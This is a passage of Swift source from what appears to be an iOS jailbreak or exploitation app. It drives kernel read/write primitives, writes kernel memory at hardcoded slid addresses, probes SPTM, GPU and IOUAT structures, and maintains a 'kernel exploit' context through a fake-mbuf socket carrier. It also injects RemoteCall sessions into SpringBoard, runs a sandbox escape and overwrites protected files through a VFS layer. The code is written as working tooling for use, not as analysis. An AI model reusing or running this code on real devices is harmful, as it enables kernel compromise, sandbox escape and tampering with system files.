            self.dlog(String(format: "[SPTMDIAG] H=%016llx H0=%016llx H10=%016llx H18=%016llx H620=%016llx H638=%016llx", hp, ds_kread64(hp), ds_kread64(hp + 0x10), ds_kread64(hp + 0x18), ds_kread64(hp + 0x620), ds_kread64(hp + 0x638)))
            if hp >= 0xffffff0000000000 {
                DispatchQueue.global(qos: .userInitiated).async {
                    var n = 0, fwc = 0, apc = 0, rises = 0
                    var last: UInt64 = 0
                    let deadline = Date().addingTimeInterval(30)
                    while Date() < deadline {
                        let v = ds_kread64(hp + 0x10)
                        let f1 = (v >> 8) & 0xff
                        let f0 = v & 0xff
                        if f1 != 0 { fwc += 1 }
                        if f0 != 0 { apc += 1 }
                        if f1 != 0 && last == 0 { rises += 1 }
                        last = f1
                        n += 1
                        if (n & 0xff) == 0 { usleep(100) }
                    }
                    self.dlog("[SPTMDIAG] Hlock n=\(n) fw=\(fwc) ap=\(apc) rises=\(rises)")
                }
                DispatchQueue.global(qos: .utility).async {
                    var ns = 0
                    var nz = 0
                    var maxst: UInt32 = 0
                    var hist = [Int](repeating: 0, count: 8)
                    let deadline = Date().addingTimeInterval(36)
                    while Date() < deadline {
                        for i in 0..<65 {
                            let v = UInt32(truncatingIfNeeded: ds_kread64(hp + 0x20 + UInt64(i * 24)))
                            if v != 0 { nz += 1 }
                            if v < 8 { hist[Int(v)] += 1 } else { hist[7] += 1 }
                            if v > maxst { maxst = v }
                        }
                        ns += 1
                        usleep(200_000)
                    }
                    self.dlog("[SPTMDIAG] Hflush samples=\(ns) nz=\(nz) max=\(maxst) h0=\(hist[0]) h1=\(hist[1]) h2=\(hist[2]) hx=\(hist[7])")
                }
            }
        }
        self.dlog("[SPTMDIAG] base=0x\(String(self.kernbase, radix: 16)) slide=0x\(String(slide, radix: 16))")
        self.dlog(String(format: "[SPTMDIAG] iouat_status=0x%08x (1=on,2=off) iouat_mode=0x%016llx v6a8=0x%016llx v6a0=0x%016llx", st, mode, v6a8, v6a0))
        self.dlog(String(format: "[SPTMDIAG] gpu_obj=0x%016llx uat_state=0x%016llx", gpuobj, uat))
        var globs = "[SPTMDIAG] globs:"
        for off in [0x690, 0x698, 0x6a0, 0x6a8, 0x6b0, 0x6b8] {
            globs += String(format: " +%x=%llx", off, ds_kread64(0xfffffff00ad76000 + slide + UInt64(off)))
        }
        self.logmsg(globs)
        // v22: enable IOUAT debug logging (byte 0xad766a0: bit0 verbose map/unmap, bit1 set/remove ctx id)
        let dbgAddr = 0xfffffff00ad766a0 + slide
        let dbgOld = ds_kread8(dbgAddr)
        if (dbgOld & 0x2) == 0 {
            ds_kwrite8(dbgAddr, dbgOld | 3)
            let dbgNew = ds_kread8(dbgAddr)
            self.dlog(String(format: "[SPTMDIAG] iouat dbg byte 0xad766a0: 0x%02x -> 0x%02x", dbgOld, dbgNew))
        } else {
            self.dlog(String(format: "[SPTMDIAG] iouat dbg byte 0xad766a0 already 0x%02x", dbgOld))
        }
        let v6b0 = ds_kread64(0xfffffff00ad76000 + slide + 0x6b0)
        let v6b8 = ds_kread64(0xfffffff00ad76000 + slide + 0x6b8)
        if v6b0 >= 0xffffff0000000000 { self.diagDumpObject("g6b0", v6b0) }
        if v6b8 >= 0xffffff0000000000 { self.diagDumpObject("g6b8", v6b8) }
        if v6a8 >= 0xffffff0000000000 { self.diagDumpObject("v6a8", v6a8) }
        self.diagIOKit()
        DispatchQueue.global(qos: .userInitiated).async {
            if let sb = self.sbProc {
                let p = Unmanaged.passUnretained(sb).toOpaque()
                let g = lara_gpu_probe_with_rc(p)
                self.dlog("[SPTMDIAG] sbprobe ret=\(g)")
            } else {
                self.dlog("[SPTMDIAG] sbprobe no sbProc")
            }
        }
        DispatchQueue.global(qos: .userInitiated).async {
            let n = lara_proc_census()
            self.dlog("[SPTMDIAG] census n=\(n)")
        }
        self.diagIOGPUProbe()
        // v36: SPTM frame table = [0x7c53578], index=(paddr-lo)>>14 * 16, +0 u16 = inflight
        let fbase = 0xfffffff007c53000 + slide
        let fflag = Int(ds_kread8(fbase + 0x538))
        let flo = ds_kread64(fbase + 0x550)
        let fhi = ds_kread64(fbase + 0x558)
        let frgn = Int(ds_kread32(fbase + 0x598))
        let frtbl = ds_kread64(fbase + 0x5a0)
        let ffe = ds_kread64(fbase + 0x578)
        let fn = fhi > flo ? Int((fhi - flo) >> 14) : 0
        self.dlog(String(format: "[SPTMDIAG] fte flag=%d lo=0x%llx hi=0x%llx regions=%d rtbl=0x%016llx ffe=0x%016llx n=%d", fflag, flo, fhi, frgn, frtbl, ffe, fn))
        if ffe >= 0xffffff0000000000 && fn > 0 {
            let lim = min(fn, 8192)
            var nz = 0
            var first = -1
            for i in 0..<lim { if ds_kread16(ffe + UInt64(i * 16)) != 0 { nz += 1; if first < 0 { first = i } } }
            self.dlog("[SPTMDIAG] fte inflight nz=\(nz) of \(lim) first=\(first)")
            if first >= 0 {
                let e = ffe + UInt64(first * 16)
                self.dlog(String(format: "[SPTMDIAG] fte first idx=%d paddr=0x%llx q0=0x%016llx q1=0x%016llx", first, flo + UInt64(first) * 0x4000, ds_kread64(e), ds_kread64(e + 8)))
            }
            DispatchQueue.global(qos: .utility).async {
                var mx = 0
                let deadline = Date().addingTimeInterval(36)
                while Date() < deadline {
                    var n = 0
                    for i in 0..<lim { if ds_kread16(ffe + UInt64(i * 16)) != 0 { n += 1 } }
                    if n > mx { mx = n }
                    usleep(200_000)
                }
                self.dlog("[SPTMDIAG] fte inflight max=\(mx) 36s")
            }
        }
        DispatchQueue.global(qos: .utility).async {
            let wr = lara_wimg_probe()
            self.dlog("[SPTMDIAG] wimg ret=\(wr)")
        }
        DispatchQueue.global(qos: .utility).async {
            let wn = lara_wimg_churn(30)
            self.dlog("[SPTMDIAG] wimgchurn n=\(wn)")
        }
        DispatchQueue.global(qos: .utility).async {
            let bn = lara_metal_buf_churn(30)
            self.dlog("[SPTMDIAG] metalbufchurn n=\(bn)")
        }
        self.diagTriggerMetal()
        if gpuobj != 0 {
            var head = "[SPTMDIAG] obj:"
            for off in stride(from: 0, through: 0x40, by: 8) {
                head += String(format: " +%x=%llx", off, ds_kread64(gpuobj + UInt64(off)))
            }
            self.logmsg(head)
            var body = "[SPTMDIAG] obj1:"
            for off in stride(from: 0x1e0, through: 0x320, by: 8) {
                body += String(format: " +%x=%llx", off, ds_kread64(gpuobj + UInt64(off)))
            }
            self.logmsg(body)
            var watch = "[SPTMDIAG] ptrv:"
            for off in stride(from: 0x1e0, through: 0x320, by: 8) {
                let v = ds_kread64(gpuobj + UInt64(off))
                if v >= 0xffffff0000000000 {
                    watch += String(format: " %x->%llx", off, ds_kread64(v))
                }
            }
            self.logmsg(watch)
        }
    }

    func cancelRun() {
        guard dsrunning else { return }
        ds_request_cancel()
        dsstatus = L("Cancelling...")
        print("[run] cancel requested")
        fflush(stdout)
        logmsg("(ds) cancel requested")
    }

    private static let recentLogLimit = 32_768

    // Main-thread only (called from logmsg's main-queue block).
    func appendLog(_ message: String) {
        log += message + "\n"
        if log.count > Self.recentLogLimit * 2 {
            let target = log.count - Self.recentLogLimit
            let cut = log.index(log.startIndex, offsetBy: target)
            // Prefer the next line boundary so partial lines are not shown.
            if let newline = log[cut...].firstIndex(of: "\n") {
                log = String(log[log.index(after: newline)...])
            } else {
                log = String(log[cut...])
            }
        }
    }

    func logmsg(_ message: String) {
        DispatchQueue.main.async {
            self.appendLog(message)
            globallogger.log(message)
        }
    }

    func dlog(_ message: String) {
        let f = DateFormatter()
        f.dateFormat = "HH:mm:ss.SSS"
        logmsg("[\(f.string(from: Date()))] " + message)
    }
    
    func kread64(address: UInt64) -> UInt64 {
        guard dsready else { return 0 }
        return ds_kread64(address)
    }
    
    func kwrite64(address: UInt64, value: UInt64) {
        guard dsready else { return }
        ds_kwrite64(address, value)
    }
    
    func kread32(address: UInt64) -> UInt32 {
        guard dsready else { return 0 }
        return ds_kread32(address)
    }
    
    func kwrite32(address: UInt64, value: UInt32) {
        guard dsready else { return }
        ds_kwrite32(address, value)
    }
    
    func panic() {
        guard dsready else { return }
        // libkrw port: writing kernel_base would hit read-only/SPTM memory and panic.
        globallogger.log("panic disabled in data-only libkrw port (RO write not supported)")
    }

    func respring() {
        guard !showrespring, !respringInProgress else { return }
        if lifecycleTeardownInFlight {
            logmsg("(respring) waiting for lifecycle teardown to finish...")
            DispatchQueue.main.asyncAfter(deadline: .now() + 0.4) { [weak self] in
                self?.respring()
            }
            return
        }
        respringInProgress = true
        logmsg("(respring) preparing: tearing down RemoteCall and carrier first")
        // Never trigger the respring overlay until cleanupQueue has finished
        // destroying RemoteCall and the socket carrier.  If an exploit run is
        // active, teardown is deferred until the cancelled run exits, then the
        // completion below shows the overlay.  Do not auto-reinit after a
        // respring.
        teardownForLifecycle(reason: "respring", completion: { [weak self] in
            guard let self else { return }
            self.respringInProgress = false
            guard !self.lifecycleTeardownInFlight else { return }
            self.logmsg("(respring) teardown complete; triggering respring overlay")
            self.showrespring = true
            DispatchQueue.main.asyncAfter(deadline: .now() + 2.0) { [weak self] in
                guard let self else { return }
                if self.showrespring {
                    self.showrespring = false
                    self.logmsg("(respring) overlay cleared")
                }
            }
        }, reinitAfter: false, waitSeconds: 10.0)
    }

    // MARK: - App lifecycle teardown / foreground re-init

    func teardownForLifecycle(reason: String, completion: (() -> Void)? = nil,
                              reinitAfter: Bool = true, waitSeconds: Double = 3.0) {
        print("[lifecycle] teardownForLifecycle reason=\(reason) inFlight=\(lifecycleTeardownInFlight) dsrunning=\(dsrunning) dsready=\(dsready) rcready=\(rcready) reinit=\(reinitAfter)")
        fflush(stdout)
        if lifecycleTeardownInFlight {
            logmsg("lifecycle teardown already in flight (\(reason))")
            completion?()
            return
        }
        if dsrunning {
            pendingTeardownReason = reason
            pendingTeardownCompletion = completion
            pendingTeardownReinitAfter = reinitAfter
            pendingTeardownWaitSeconds = waitSeconds
            ds_request_cancel()
            logmsg("lifecycle teardown deferred until exploit init exits (\(reason))")
            return
        }
        performLifecycleTeardown(reason: reason, completion: completion,
                                 reinitAfter: reinitAfter, waitSeconds: waitSeconds)
    }

    private func performLifecycleTeardown(reason: String, completion: (() -> Void)? = nil,
                                          reinitAfter: Bool = true, waitSeconds: Double = 3.0) {
        guard !lifecycleTeardownInFlight else {
            completion?()
            return
        }
        lifecycleTeardownInFlight = true
        sceneResume.invalidate()
        bumpLifecycleGeneration()
        ch_remote_begin_drain()
        let hadDs = dsready || ds_is_ready()
        let hadRc = rcready || rcrunning || sbProc != nil || ytProc != nil
        if reinitAfter {
            if hadDs { wasDsReadyBeforeLifecycle = true }
            if hadRc { wasRcReadyBeforeLifecycle = true }
        } else {
            wasDsReadyBeforeLifecycle = false
            wasRcReadyBeforeLifecycle = false
        }
        let proc = sbProc
        let yt = ytProc
        sbProc = nil
        ytProc = nil
        rcready = false
        rcrunning = false
        rcLastError = nil
        dsready = false
        dsrunning = false
        dsattempted = false
        dsfailed = false
        vfsready = false
        vfsrunning = false
        sbxready = false
        sbxrunning = false
        logmsg("lifecycle teardown (\(reason)): hadDs=\(hadDs) hadRc=\(hadRc)")
        print("[lifecycle] perform teardown begin reason=\(reason) hadDs=\(hadDs) hadRc=\(hadRc) proc=\(proc != nil) yt=\(yt != nil)")
        fflush(stdout)
        let sem = DispatchSemaphore(value: 0)
        cleanupQueue.async {
            print("[lifecycle] cleanupQueue: destroy remote call begin")
            fflush(stdout)
            ch_remote_wait_drain()
            cy_clear_external_proc()
            proc?.destroy()
            print("[lifecycle] cleanupQueue: destroy remote call done; yt begin")
            fflush(stdout)
            yt?.destroy()
            print("[lifecycle] cleanupQueue: ds_fini begin")
            fflush(stdout)
            ds_fini()
            print("[lifecycle] cleanupQueue: ds_fini done")
            fflush(stdout)
            sem.signal()
        }
        let waitResult = sem.wait(timeout: .now() + waitSeconds)
        let done = (waitResult == .success)
        print("[lifecycle] perform teardown wait=\(done ? "done" : "TIMEOUT") reason=\(reason)")
        fflush(stdout)
        if !done {
            // Cleanup is still running on cleanupQueue; keep the teardown flag
            // set and do not trigger respring/reinit over live kernel state.
            self.logmsg("lifecycle teardown timed out (\(reason)); not reinitializing")
            cleanupQueue.async { [weak self] in
                DispatchQueue.main.async {
                    guard let self else { return }
                    self.lifecycleTeardownInFlight = false
                    self.logmsg("lifecycle teardown finished late (\(reason))")
                    completion?()
                    if reinitAfter && self.sceneIsActive {
                        self.maybeReinitAfterLifecycle()
                    }
                }
            }
            return
        }
        lifecycleTeardownInFlight = false
        self.logmsg("lifecycle teardown done (\(reason))")
        completion?()
        if reinitAfter && self.sceneIsActive {
            self.maybeReinitAfterLifecycle()
        }
    }

    func terminateForLifecycle() {
        sceneIsActive = false
        sceneResume.invalidate()
        bumpLifecycleGeneration()
        ch_remote_begin_drain()
        ds_request_cancel()
        if dsrunning, let signal = dsRunSignal {
            // ds_run may still be touching ANE/KRW state; wait briefly for it
            // to exit before ds_fini() runs on the cleanup queue.
            if signal.wait(timeout: .now() + 2) == .timedOut {
                print("[lifecycle] termination: exploit init still running")
                fflush(stdout)
            }
        }
        let proc = sbProc
        let yt = ytProc
        sbProc = nil
        ytProc = nil
        rcready = false
        rcrunning = false
        dsready = false
        dsrunning = false
        // Never destroy resources concurrently with a still-running resume.
        // Only termination gets a bounded last-chance wait, never activation.
        let done = DispatchSemaphore(value: 0)
        cleanupQueue.async {
            ch_remote_wait_drain()
            cy_clear_external_proc()
            proc?.destroy()
            yt?.destroy()
            ds_fini()
            done.signal()
        }
        if done.wait(timeout: .now() + 2) == .timedOut {
            print("[lifecycle] termination cleanup still pending")
        }
        lifecycleTeardownInFlight = false
    }

    // Backgrounding keeps the kernel exploit/KRW/socket carrier alive but tears
    // down the SpringBoard RemoteCall session and its status overlays.  Keeping
    // a synthetic SpringBoard worker alive while the app is suspended allowed
    // an app-switcher kill to leave SpringBoard with a dead exception port /
    // parked thread (immediate reboot, #94 v1.0.30 log).  Foreground only
    // reinitializes RemoteCall; ds_run() is never rerun.
    func suspendForBackground(completion: @escaping () -> Void) {
        // An active → inactive change can arrive before the first cleanup
        // finishes. Record the latest scene even when that cleanup is enough.
        sceneIsActive = false
        let alreadyInactive = appInBackground
        appInBackground = true
        guard !alreadyInactive, !backgroundSuspendInFlight, !lifecycleTeardownInFlight else {
            completion()
            return
        }
        backgroundSuspendInFlight = true
        sceneResume.invalidate(suspended: dsready)
        bumpLifecycleGeneration()
        ch_remote_begin_drain()
        let hadRc = wasRcReadyBeforeLifecycle || rcready || rcrunning || sbProc != nil || ytProc != nil
        if ds_hw_mte_enabled() != 0 && !rcready && sbProc == nil && ytProc == nil {
            wasRcReadyBeforeLifecycle = false
        } else {
            wasRcReadyBeforeLifecycle = hadRc
        }
        let proc = sbProc
        let yt = ytProc
        sbProc = nil
        ytProc = nil
        rcready = false
        rcrunning = false
        rcLastError = nil
        print("[lifecycle] suspendForBackground begin hadRc=\(hadRc) proc=\(proc != nil) yt=\(yt != nil)")
        fflush(stdout)
        logmsg("lifecycle background: suspending RemoteCall/carrier (hadRc=\(hadRc)); exploit context preserved")
        cleanupQueue.async { [weak self] in
            // Wait for any in-flight whole SpringBoard operation before
            // touching overlays, clearing session or destroying RemoteCall.
            ch_remote_wait_drain()
            if let proc, !proc.isBroken && proc.isTargetAlive {
                cy_stop_all_status_overlays()
            }
            let preserveTheme = (proc != nil && !proc!.isBroken && proc!.isTargetAlive)
            cy_quiesce_external_proc()
            cy_clear_external_proc_preserving_theme(preserveTheme)
            proc?.destroy()
            yt?.destroy()
            // Restore the kernel socket queue and close the carrier fds so an
            // app-switcher SIGKILL cannot tear down a socket pointing at our
            // user-page fake mbuf (#94). On MTE hardware the ANE backend is
            // released after carrier setup, so a closed carrier could not be
            // recreated on foreground; keep it active there.
            if ds_mte_carrier_only() != 0 {
                // MTE hardware: the ANE backend is released after carrier
                // setup, so a closed carrier could not be recreated on
                // foreground. Keep it active there only.
                print("[lifecycle] suspendForBackground: MTE carrier-only runtime active; keeping socket carrier active")
            } else {
                // Always restore the kernel socket queue and close the
                // carrier fds on background (including Terminus runtime).
                // Keeping a user-page fake mbuf socket alive risks an
                // sbflush panic when the app is swiped away/killed.
                ds_suspend_carrier()
            }
            print("[lifecycle] suspendForBackground cleanup done (carrier suspended)")
            fflush(stdout)
            DispatchQueue.main.async {
                guard let self else { return }
                self.backgroundSuspendInFlight = false
                completion()
                if self.sceneIsActive && !self.lifecycleTeardownInFlight {
                    if self.dsready { self.sceneResume.grantResume() }
                    self.handleSceneBecameActive()
                }
            }
        }
    }

    private func resumeAfterBackground() {
        guard sceneIsActive, dsready, !backgroundSuspendInFlight, !lifecycleTeardownInFlight else { return }
        let generation = lifecycleGeneration
        let resumeStart = CFAbsoluteTimeGetCurrent()
        let started = sceneResume.start(on: cleanupQueue, operation: { ds_resume_carrier() }) { [weak self] result in
            guard let self, self.lifecycleGeneration == generation, self.sceneIsActive,
                  self.dsready, !self.lifecycleTeardownInFlight, !self.backgroundSuspendInFlight else { return }
            self.objectWillChange.send()
            let resumeMs = (CFAbsoluteTimeGetCurrent() - resumeStart) * 1000.0
            print(String(format: "[lifecycle] resumeAfterBackground carrier=%d hadRc=%d resume_ms=%.1f", result, self.wasRcReadyBeforeLifecycle ? 1 : 0, resumeMs))
            fflush(stdout)
            guard result == 0 else {
                // Keep wasRcReadyBeforeLifecycle so the next foreground event /
                // retry still rebuilds RemoteCall instead of dropping it until
                // respring/reboot.
                self.rcLastError = "Background resume failed (\(result)); retrying."
                self.logmsg("lifecycle foreground: resume failed (\(result)); scheduling retry")
                DispatchQueue.main.asyncAfter(deadline: .now() + 0.5) { [weak self] in
                    guard let self, self.sceneIsActive, self.dsready,
                          !self.backgroundSuspendInFlight, !self.lifecycleTeardownInFlight else { return }
                    self.sceneResume.grantResume()
                    self.resumeAfterBackground()
                }
                return
            }
            if self.wasRcReadyBeforeLifecycle {
                self.wasRcReadyBeforeLifecycle = false
                self.logmsg("lifecycle foreground: carrier resumed (\(result)); reinitializing RemoteCall only")
                self.rcinitRecovering(process: "SpringBoard", migbypass: false)
            } else {
                self.logmsg("lifecycle foreground: carrier resumed (\(result)); exploit context preserved")
            }
        }
        if started {
            wasDsReadyBeforeLifecycle = false
            objectWillChange.send()
            logmsg("lifecycle foreground: resuming on cleanup queue")
        }
    }

    // Reinitialize RemoteCall with one clean retry if the first attempt fails
    // after a background/foreground cycle (stale SpringBoard exception state).
    func rcinitRecovering(process: String, migbypass: Bool = false, attempts: Int = 2) {
        rcinit(process: process, migbypass: migbypass) { [weak self] ok in
            guard let self else { return }
            if ok { return }
            // A quarantined broken session cannot be reused on the same
            // SpringBoard process; a respring clears the quarantine.
            if let error = self.rcLastError, error.contains("respring before reinitializing") {
                // A background/home suspend can quarantine the stale session;
                // clear the quarantine gate and retry a clean rebuild.
                rc_term_quarantine_clear_all()
                self.logmsg("lifecycle foreground: cleared stale RemoteCall quarantine; retrying")
            }
            guard attempts > 1, self.sceneIsActive, self.dsready, !self.backgroundSuspendInFlight else { return }
            self.logmsg("lifecycle foreground: RemoteCall init failed; cleaning stale state and retrying")
            self.cleanupQueue.async {
                cy_clear_external_proc()
                DispatchQueue.main.asyncAfter(deadline: .now() + 0.5) { [weak self] in
                    guard let self, self.sceneIsActive, self.dsready,
                          !self.rcready, !self.rcrunning, !self.backgroundSuspendInFlight else { return }
                    self.rcinitRecovering(process: process, migbypass: migbypass, attempts: attempts - 1)
                }
            }
        }
    }

    private func rebuildStaleRemoteCall(_ proc: RemoteCall, reason: String) {
        logmsg("lifecycle foreground: \(reason); tearing down stale RemoteCall and reinitializing")
        sceneResume.invalidate()
        bumpLifecycleGeneration()
        ch_remote_begin_drain()
        rcready = false
        rcrunning = false
        sbProc = nil
        ytProc = nil
        let generation = lifecycleGeneration
        cleanupQueue.async { [weak self] in
            ch_remote_wait_drain()
            cy_clear_external_proc()
            proc.destroy()
            DispatchQueue.main.async { [weak self] in
                guard let self, self.lifecycleGeneration == generation,
                      self.sceneIsActive, self.dsready,
                      !self.backgroundSuspendInFlight, !self.lifecycleTeardownInFlight else { return }
                self.rcinitRecovering(process: "SpringBoard", migbypass: false)
            }
        }
    }

    func handleSceneBecameActive() {
        print("[lifecycle] handleSceneBecameActive dsready=\(dsready) rcready=\(rcready) wasDs=\(wasDsReadyBeforeLifecycle) wasRc=\(wasRcReadyBeforeLifecycle) inFlight=\(lifecycleTeardownInFlight) suspend=\(backgroundSuspendInFlight)")
        fflush(stdout)
        sceneIsActive = true
        appInBackground = false
        if showrespring {
            showrespring = false
            logmsg("(respring) overlay cleared on foreground")
        }
        if backgroundSuspendInFlight {
            logmsg("lifecycle foreground: suspend still in flight; will resume when cleanup completes")
            return
        }
        guard !lifecycleTeardownInFlight, !sceneResume.running else { return }
        // Foreground may activate the socket carrier again. If the exploit was
        // still initializing while backgrounded it may have completed on the
        // ANE fallback; the resume below restores the socket carrier if needed.
        ds_clear_carrier_suspension()
        // Never rerun ds_run() on foreground: only reopen the socket carrier
        // and reinitialize RemoteCall if it was active before suspension.
        if dsready {
            if let proc = sbProc, rcready {
                let pid = proc.pid
                if proc.isBroken || (pid > 0 && kill(pid, 0) != 0 && errno == ESRCH) {
                    let why = proc.isBroken ? "RemoteCall session broken" : "SpringBoard pid \(pid) gone"
                    rebuildStaleRemoteCall(proc, reason: why)
                } else {
                    cy_resume_external_proc()
                    logmsg("lifecycle foreground: preserving exploit and RemoteCall")
                }
            } else {
                // Fast foreground resume: ds_resume_carrier switches to the
                // already-initialized Terminus ANE-direct runtime (or reopens
                // the socket carrier) without ds_run/proc-walk. Run it directly
                // on main (sub-ms) instead of queueing behind cleanup work.
                sceneResume.invalidate(suspended: false)
                let t0 = CFAbsoluteTimeGetCurrent()
                let rr = ds_resume_carrier()
                let ms = (CFAbsoluteTimeGetCurrent() - t0) * 1000.0
                print(String(format: "[lifecycle] fast resume carrier=%d hadRc=%d resume_ms=%.1f", rr, wasRcReadyBeforeLifecycle ? 1 : 0, ms))
                fflush(stdout)
                if rr == 0 {
                    if wasRcReadyBeforeLifecycle {
                        wasRcReadyBeforeLifecycle = false
                        if ds_hw_mte_enabled() != 0 {
                            logmsg("lifecycle foreground: MTE hardware — automatic RemoteCall resume disabled (tap Initialize RemoteCall manually)")
                        } else {
                            logmsg("lifecycle foreground: fast resume ok; rebuilding RemoteCall")
                            rcinitRecovering(process: "SpringBoard", migbypass: false)
                        }
                    } else {
                        logmsg("lifecycle foreground: fast resume ok; exploit preserved")
                    }
                } else {
                    rcLastError = "Background resume failed (\(rr)); retrying."
                    logmsg("lifecycle foreground: fast resume failed (\(rr)); scheduling retry")
                    DispatchQueue.main.asyncAfter(deadline: .now() + 0.5) { [weak self] in
                        guard let self, self.sceneIsActive, self.dsready,
                              !self.backgroundSuspendInFlight, !self.lifecycleTeardownInFlight else { return }
                        self.handleSceneBecameActive()
                    }
                }
            }
            return
        }
        maybeReinitAfterLifecycle()
    }

    func handleSceneResignedActive(reason: String) {
        sceneIsActive = false
        teardownForLifecycle(reason: reason)
    }

    func maybeReinitAfterLifecycle() {
        print("[lifecycle] maybeReinit active=\(sceneIsActive) inFlight=\(lifecycleTeardownInFlight) dsrunning=\(dsrunning) dsready=\(dsready) wasDs=\(wasDsReadyBeforeLifecycle) wasRc=\(wasRcReadyBeforeLifecycle)")
        fflush(stdout)
        guard sceneIsActive, !lifecycleTeardownInFlight, !dsrunning, !dsready else { return }
        guard wasDsReadyBeforeLifecycle else { return }
        wasDsReadyBeforeLifecycle = false
        let reinitRc = wasRcReadyBeforeLifecycle
        wasRcReadyBeforeLifecycle = false
        logmsg("lifecycle foreground reinit (rc=\(reinitRc))")
        run { [weak self] success in
            guard let self else { return }
            if success && reinitRc {
                self.rcinitRecovering(process: "SpringBoard", migbypass: false)
            }
        }
    }
    
    func vfsinit(completion: ((Bool) -> Void)? = nil) {
        guard dsready, hasOffsets, !vfsrunning else { return }
        vfs_setlogcallback(laramgr.vfslogcallback)
        vfs_setprogresscallback { progress in
            DispatchQueue.main.async {
                laramgr.shared.vfsprogress = progress
            }
        }
        vfsattempted = true
        vfsfailed = false
        vfsrunning = true
        vfsprogress = 0.0
        vfsOpSeq += 1
        let vseq = vfsOpSeq
        DispatchQueue.main.asyncAfter(deadline: .now() + 25.0) { [weak self] in
            guard let self, self.vfsOpSeq == vseq, self.vfsrunning else { return }
            self.vfsrunning = false
            self.vfsfailed = true
            self.vfsprogress = 1.0
            self.logmsg("\nvfs init timed out after 25s\n")
            completion?(false)
        }

        DispatchQueue.global(qos: .userInitiated).async { [weak self] in
            let r = vfs_init()
            DispatchQueue.main.async {
                guard let self = self, self.vfsOpSeq == vseq else { return }
                self.vfsready = (r == 0 && vfs_isready())
                if self.vfsready {
                    self.vfsfailed = false
                    self.logmsg("\nvfs ready!\n")
                } else {
                    self.vfsfailed = true
                    self.logmsg("\nvfs init failed.\n")
                }
                self.vfsrunning = false
                self.vfsprogress = 1.0
                completion?(self.vfsready)
            }
        }
    }

    func sbxescape(completion: ((Bool) -> Void)? = nil) {
        guard dsready, hasOffsets, !sbxrunning else { return }
        sbxattempted = true
        sbxfailed = false
        sbxrunning = true
        sbxOpSeq += 1
        let sseq = sbxOpSeq
        DispatchQueue.main.asyncAfter(deadline: .now() + 25.0) { [weak self] in
            guard let self, self.sbxOpSeq == sseq, self.sbxrunning else { return }
            self.sbxrunning = false
            self.sbxfailed = true
            self.logmsg("\nsandbox escape timed out after 25s\n")
            completion?(false)
        }

        sbx_setlogcallback(laramgr.sbxlogcallback)

        DispatchQueue.global(qos: .userInitiated).async { [weak self] in
            let r = sbx_escape(ds_get_our_proc())
            DispatchQueue.main.async {
                guard let self, self.sbxOpSeq == sseq else { return }
                self.sbxready = (r == 0)
                if self.sbxready {
                    self.sbxfailed = false
                    self.logmsg("\nsandbox escape ready!\n")
                } else {
                    self.sbxfailed = true
                    self.logmsg("\nsandbox escape failed.\n")
                }
                self.sbxrunning = false
                completion?(self.sbxready)
            }
        }
    }

    private static let sbxlogcallback: @convention(c) (UnsafePointer<CChar>?) -> Void = { msg in
        guard let msg = msg else { return }
        let s = String(cString: msg)
        DispatchQueue.main.async {
            laramgr.shared.logmsg("(sbx) " + s)
        }
    }
    
    private static let vfslogcallback: @convention(c) (UnsafePointer<CChar>?) -> Void = { msg in
        guard let msg = msg else { return }
        let s = String(cString: msg)
        DispatchQueue.main.async {
            laramgr.shared.vfsinitlog += "(vfs) " + s + "\n"
            laramgr.shared.logmsg("(vfs) " + s)
        }
    }
    
    func vfslistdir(path: String) -> [(name: String, isDir: Bool)]? {
        guard vfsready else {
            logmsg(" listdir: not ready (\(path))")
            return nil
        }
        var ptr: UnsafeMutablePointer<vfs_entry_t>?
        var count: Int32 = 0
        let r = vfs_listdir(path, &ptr, &count)
        guard r == 0, let entries = ptr else {
            logmsg(" listdir failed (\(path)) r=\(r)")
            return nil
        }
        defer { vfs_freelisting(entries) }
        
        var items: [(String, Bool)] = []
        for i in 0..<Int(count) {
            let e = entries[i]
            let name = withUnsafePointer(to: e.name) { p in
                p.withMemoryRebound(to: CChar.self, capacity: 256) { String(cString: $0) }
            }
            items.append((name, e.d_type == 4))
        }
        logmsg(" listdir \(path) -> \(items.count)")
        return items.sorted { $0.0.lowercased() < $1.0.lowercased() }
    }
    
    func vfsread(path: String, maxSize: Int = 512 * 1024) -> Data? {
        guard vfsready else { return nil }
        let fsz = vfs_filesize(path)
        if fsz <= 0 { return nil }
        let toRead = min(Int(fsz), maxSize)
        var buf = [UInt8](repeating: 0, count: toRead)
        let n = vfs_read(path, &buf, toRead, 0)
        if n <= 0 { return nil }
        return Data(buf.prefix(Int(n)))
    }
    
    func vfswrite(path: String, data: Data) -> Bool {
        guard vfsready else { return false }
        return data.withUnsafeBytes { ptr in
            let n = vfs_write(path, ptr.baseAddress, data.count, 0)
            return n > 0
        }
    }
    
    func vfssize(path: String) -> Int64 {
        guard vfsready else { return -1 }
        return vfs_filesize(path)
    }
    
    func vfsoverwritefromlocalpath(target: String, source: String) -> Bool {
        print("(vfs) target \(source) -> \(target)")
        
        guard vfsready else {
            print("(vfs) not ready")
            return false
        }
        
        guard FileManager.default.fileExists(atPath: source) else {
            print("(vfs) source file not found: \(source)")
            return false
        }
        
        let r = vfs_overwritefile(target, source)
        
        print("(vfs) vfs_overwritefile returned: \(r)")
        
        if r == 0 {
            print("(vfs) file overwritten")
        } else {
            print("(vfs) failed to overwrite file")
        }
        
        return r == 0
    }
    
    func vfsoverwritewithdata(target: String, data: Data) -> Bool {
        guard vfsready else { return false }
        let tmp = NSTemporaryDirectory() + "vfs_src_\(arc4random()).bin"
        do { try data.write(to: URL(fileURLWithPath: tmp)) } catch { return false }
        let ok = vfsoverwritefromlocalpath(target: target, source: tmp)
        try? FileManager.default.removeItem(atPath: tmp)
        return ok
    }
    
    private func sbxoverwrite(path: String, data: Data) -> (ok: Bool, message: String) {
        let immutableMessage = clearImmutableForOverwriteIfNeeded(path: path)
        let fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0o644)
        if fd == -1 {
            let prefix = immutableMessage.map { "\($0), " } ?? ""
            return (false, "\(prefix)sbx open failed: errno=\(errno) \(String(cString: strerror(errno)))")
        }
        defer { close(fd) }
        
        var total = 0
        let wroteAll = data.withUnsafeBytes { ptr -> Bool in
            guard let base = ptr.baseAddress else { return ptr.count == 0 }
            while total < ptr.count {
                let n = write(fd, base.advanced(by: total), ptr.count - total)
                if n <= 0 { return false }
                total += n
            }
            return true
        }
        
        if !wroteAll {
            return (false, "sbx write failed: errno=\(errno) \(String(cString: strerror(errno)))")
        }

        if ftruncate(fd, off_t(total)) != 0 {
            return (false, "sbx truncate failed: errno=\(errno) \(String(cString: strerror(errno)))")
